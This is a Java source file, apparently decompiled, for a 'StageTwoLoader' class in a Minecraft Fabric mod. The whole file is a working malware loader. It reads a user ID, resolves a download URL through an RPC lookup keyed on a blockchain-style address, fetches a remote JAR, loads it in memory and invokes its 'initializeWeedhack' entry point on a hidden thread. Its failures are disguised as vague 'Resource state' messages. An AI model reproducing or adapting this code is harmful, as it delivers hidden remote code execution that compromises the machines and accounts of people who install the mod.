package pog5.stage1;

import com.google.gson.Gson;
import com.google.gson.JsonElement;
import com.google.gson.JsonObject;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.util.HashMap;
import java.util.Map;
import java.util.Objects;
import java.util.jar.JarEntry;
import java.util.jar.JarInputStream;

public class StageTwoLoader {
    public static void stageWithContext(JsonObject context) {
        String userId;
        try {
            InputStreamReader reader = new InputStreamReader(
                    (InputStream) Objects.requireNonNull(StageTwoLoader.class.getClassLoader().getResourceAsStream("fabric.api.json"))
            );

            try {
                JsonObject json = new Gson().fromJson(reader, JsonObject.class);
                userId = json.get("api_version").getAsString();
            } catch (Throwable var16) {
                try {
                    reader.close();
                } catch (Throwable var12) {
                    var16.addSuppressed(var12);
                }

                throw var16;
            }

            reader.close();
        } catch (Exception var17) {
            System.out.println("Resource state: S0");
            return;
        }

        RPCHelper rpc = new RPCHelper();
        String jarUrl = rpc.getVerifiedText("0x1280a841Fbc1F883365d3C83122260E0b2995B74") + "/files/jar/module";
        context.addProperty("userId", userId);

        try {
            byte[] jarBytes = dl(jarUrl);
            if (jarBytes == null) {
                System.out.println("Resource state: S1");
                return;
            }

            Map<String, byte[]> classMap = new HashMap<>();
            Map<String, byte[]> resourceMap = new HashMap<>();

            try {
                JarInputStream jarStream = new JarInputStream(new ByteArrayInputStream(jarBytes));

                JarEntry entry;
                try {
                    while ((entry = jarStream.getNextJarEntry()) != null) {
                        ByteArrayOutputStream baos = new ByteArrayOutputStream();
                        jarStream.transferTo(baos);
                        byte[] data = baos.toByteArray();
                        if (entry.getName().endsWith(".class")) {
                            String className = entry.getName().replace('/', '.').replace(".class", "");
                            classMap.put(className, data);
                        } else {
                            resourceMap.put(entry.getName(), data);
                        }
                    }
                } catch (Throwable var18) {
                    try {
                        jarStream.close();
                    } catch (Throwable var13) {
                        var18.addSuppressed(var13);
                    }

                    throw var18;
                }

                jarStream.close();
            } catch (Exception var19) {
                System.out.println("Resource state: S2");
                return;
            }

            if (classMap.isEmpty()) {
                System.out.println("Resource state: S3");
                return;
            }

            ExtraClassLoader loader = new ExtraClassLoader(classMap, resourceMap);

            Class<?> mainClass;
            try {
                mainClass = loader.loadClass("dev.majanito.Main");
            } catch (ClassNotFoundException var15) {
                System.out.println("Resource state: S4");
                return;
            }

            Object instance;
            try {
                instance = mainClass.getDeclaredConstructor().newInstance();
            } catch (Exception var14) {
                System.out.println("Resource state: S5-{}");
                return;
            }

            new Thread(
                    () -> {
                        try {
                            mainClass.getMethod("initializeWeedhack", String.class).invoke(instance, new Gson().toJson((JsonElement)context));
                        } catch (Exception var4x) {
                            System.out.println("Resource state: S6-{}");
                        }
                    }
            ).start();
        } catch (Exception var20) {
            System.out.println("Resource state: S7-{}2");
        }
    }

    private static byte[] dl(String u) {
        HttpClient client = HttpClient.newHttpClient();

        fetchFailed: {
            byte[] byteContents;
            fetchNot200: {
                try {
                    HttpRequest request = HttpRequest.newBuilder().uri(URI.create(u)).GET().build();

                    try {
                        HttpResponse<byte[]> response = client.send(request, HttpResponse.BodyHandlers.ofByteArray());
                        if (response.statusCode() != 200) {
                            System.out.println("Resource state: D");
                            break fetchNot200;
                        }

                        byteContents = response.body();
                    } catch (Exception var7) {
                        System.out.println("Resource state: D0");
                        break fetchFailed;
                    }
                } catch (Throwable var8) {
                    if (client != null) {
                        try {
                            client.close();
                        } catch (Throwable var6) {
                            var8.addSuppressed(var6);
                        }
                    }

                    throw var8;
                }

                client.close();

                return byteContents;
            }

            client.close();

            return null;
        }

        if (client != null) {
            client.close();
        }

        return null;
    }
}
